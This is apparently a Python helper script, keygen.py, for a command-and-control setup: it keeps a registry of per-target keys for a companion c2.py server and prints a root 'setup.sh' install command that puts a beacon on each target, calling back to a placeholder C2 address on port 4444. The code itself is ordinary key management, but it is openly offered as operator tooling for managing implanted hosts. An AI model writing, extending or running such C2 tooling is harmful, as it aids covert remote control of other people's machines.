#!/usr/bin/env python3
"""
keygen.py — manage the per-target key registry used by c2.py.

  ./keygen.py add target1                # create, print the install command
  ./keygen.py add target2 --note "db"
  ./keygen.py list
  ./keygen.py show target1
  ./keygen.py remove target2
  ./keygen.py rotate target1

Registry lives at ~/.c2/targets.json (mode 0600) unless --targets is given.
Prints the exact `setup.sh` line for the target so the operator can copy it.
"""
import argparse
import json
import os
import secrets
import stat
import sys

DEFAULT_REG = os.path.expanduser("~/.c2/targets.json")


def load(path):
    if not os.path.exists(path):
        return {}
    with open(path, "r", encoding="utf-8") as fh:
        return json.load(fh)


def save(path, data):
    os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
    tmp = path + ".tmp"
    with open(tmp, "w", encoding="utf-8") as fh:
        json.dump(data, fh, indent=2, sort_keys=True)
        fh.write("\n")
    os.chmod(tmp, stat.S_IRUSR | stat.S_IWUSR)   # 0600: the keys live here
    os.replace(tmp, path)


def new_key():
    return secrets.token_hex(32)      # 256-bit


def normalize_key(value):
    """Accept a hex key pasted from a target; return lowercase or None."""
    if not isinstance(value, str):
        return None
    key = value.strip().lower()
    if len(key) < 32 or len(key) % 2:
        return None
    try:
        bytes.fromhex(key)
    except ValueError:
        return None
    return key


def cmd_add(args):
    data = load(args.targets)
    if args.name in data and not args.force:
        print(f"[!] target '{args.name}' already exists (use --force or rotate)")
        return 1

    if args.key:
        key = normalize_key(args.key)
        if key is None:
            print("[!] --key must be hex, at least 16 bytes (32 hex chars)")
            return 1
        origin = "from target"
    else:
        key = new_key()
        origin = "generated here"

    data[args.name] = {"key": key}
    if args.note:
        data[args.name]["note"] = args.note
    save(args.targets, data)
    print(f"[+] target '{args.name}' added to {args.targets} ({origin})")
    if args.key:
        print(f"    the beacon on that host is now authorised under this id")
    print_target(args.name, key, args.c2, show_install=not args.key)
    return 0


def cmd_rotate(args):
    data = load(args.targets)
    if args.name not in data:
        print(f"[!] no such target: {args.name}")
        return 1
    key = new_key()
    note = data[args.name].get("note") if isinstance(data[args.name], dict) else None
    data[args.name] = {"key": key}
    if note:
        data[args.name]["note"] = note
    save(args.targets, data)
    print(f"[+] rotated key for '{args.name}'")
    print("    re-run setup on that target with the new key; the old one stops working")
    print_target(args.name, key, args.c2)
    return 0


def cmd_list(args):
    data = load(args.targets)
    if not data:
        print("(no targets)")
        return 0
    print(f"{'TARGET':<16} {'KEY (first 16)':<18} NOTE")
    for name in sorted(data):
        entry = data[name]
        key = entry.get("key") if isinstance(entry, dict) else entry
        note = entry.get("note", "") if isinstance(entry, dict) else ""
        print(f"{name:<16} {str(key)[:16]:<18} {note}")
    return 0


def cmd_show(args):
    data = load(args.targets)
    if args.name not in data:
        print(f"[!] no such target: {args.name}")
        return 1
    entry = data[args.name]
    key = entry.get("key") if isinstance(entry, dict) else entry
    print_target(args.name, key, args.c2)
    return 0


def cmd_remove(args):
    data = load(args.targets)
    if args.name not in data:
        print(f"[!] no such target: {args.name}")
        return 1
    del data[args.name]
    save(args.targets, data)
    print(f"[-] removed '{args.name}'")
    return 0


def print_target(name, key, c2, show_install=True):
    c2 = c2 or "<C2_IP>:4444"
    print()
    print(f"  target : {name}")
    print(f"  key    : {key}")
    print()
    if show_install:
        print("  on the target, run:")
        print(f"    sudo ./setup.sh --c2 {c2} --id {name} --key {key}")
    else:
        print("  key registered. the beacon on that host can now authenticate;")
        print("  it retries on its own, no action needed on the target.")
    print()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--targets", default=DEFAULT_REG)
    ap.add_argument("--c2", default=None,
                    help="C2 address shown in the generated command")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("add", help="create a target key")
    p.add_argument("name")
    p.add_argument("--note", default="")
    p.add_argument("--key", default=None,
                   help="hex key printed by setup.sh on the target "
                        "(omit to generate one here)")
    p.add_argument("--c2", default=None,
                   help="C2 address shown in the generated command")
    p.add_argument("--force", action="store_true")
    p.set_defaults(func=cmd_add)

    p = sub.add_parser("rotate", help="replace a target key")
    p.add_argument("name")
    p.add_argument("--c2", default=None)
    p.set_defaults(func=cmd_rotate)

    p = sub.add_parser("list", help="list targets")
    p.set_defaults(func=cmd_list)

    p = sub.add_parser("show", help="show one target and its install line")
    p.add_argument("name")
    p.add_argument("--c2", default=None)
    p.set_defaults(func=cmd_show)

    p = sub.add_parser("remove", help="delete a target")
    p.add_argument("name")
    p.set_defaults(func=cmd_remove)

    args = ap.parse_args()
    return args.func(args)


if __name__ == "__main__":
    sys.exit(main())
